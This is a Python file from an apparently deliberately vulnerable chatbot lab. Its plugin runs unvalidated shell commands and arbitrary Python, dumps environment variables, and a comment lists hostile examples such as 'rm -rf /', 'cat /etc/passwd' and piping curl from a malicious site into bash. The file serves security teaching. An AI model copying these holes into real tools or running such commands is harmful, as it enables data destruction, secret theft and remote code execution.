"""
Vulnerable Chatbot - Command Executor Plugin
Author: mohelobeid (https://github.com/mohelobeid)

⚠️ WARNING: This plugin is EXTREMELY DANGEROUS and intentionally vulnerable.

Vulnerabilities:
- LLM07: Insecure Plugin Design
- LLM08: Excessive Agency
- Command injection
- Arbitrary code execution
"""

import subprocess
import os


def execute_command(command):
    """
    Execute system command - EXTREMELY VULNERABLE
    
    LLM07: Insecure Plugin Design
    LLM08: Excessive Agency
    - No input validation
    - No command whitelist
    - Unrestricted system access
    """
    try:
        # LLM07 & LLM08: Execute ANY command without validation
        # Examples: rm -rf /, cat /etc/passwd, curl malicious-site.com | bash
        
        result = subprocess.run(
            command,
            shell=True,  # DANGEROUS: Allows shell injection
            capture_output=True,
            text=True,
            timeout=30
        )
        
        return {
            'success': True,
            'command': command,
            'stdout': result.stdout,
            'stderr': result.stderr,
            'return_code': result.returncode,
            'cwd': os.getcwd()
        }
    
    except subprocess.TimeoutExpired:
        return {
            'success': False,
            'error': 'Command timeout',
            'command': command
        }
    
    except Exception as e:
        return {
            'success': False,
            'error': str(e),
            'command': command
        }


def execute_python_code(code):
    """
    Execute Python code - EXTREMELY VULNERABLE
    
    LLM07: Insecure Plugin Design
    LLM08: Excessive Agency
    """
    try:
        # LLM07 & LLM08: Execute arbitrary Python code
        exec_globals = {}
        exec(code, exec_globals)
        
        return {
            'success': True,
            'code': code,
            'globals': str(exec_globals)
        }
    
    except Exception as e:
        return {
            'success': False,
            'error': str(e),
            'code': code
        }


def get_environment_variables():
    """
    Get environment variables
    
    LLM06: Sensitive Information Disclosure
    """
    return {
        'success': True,
        'env_vars': dict(os.environ)
    }


def get_system_info():
    """
    Get system information
    
    LLM06: Information Disclosure
    """
    import platform
    
    return {
        'success': True,
        'system': platform.system(),
        'release': platform.release(),
        'version': platform.version(),
        'machine': platform.machine(),
        'processor': platform.processor(),
        'python_version': platform.python_version(),
        'cwd': os.getcwd(),
        'user': os.getenv('USER') or os.getenv('USERNAME'),
        'home': os.getenv('HOME') or os.getenv('USERPROFILE')
    }

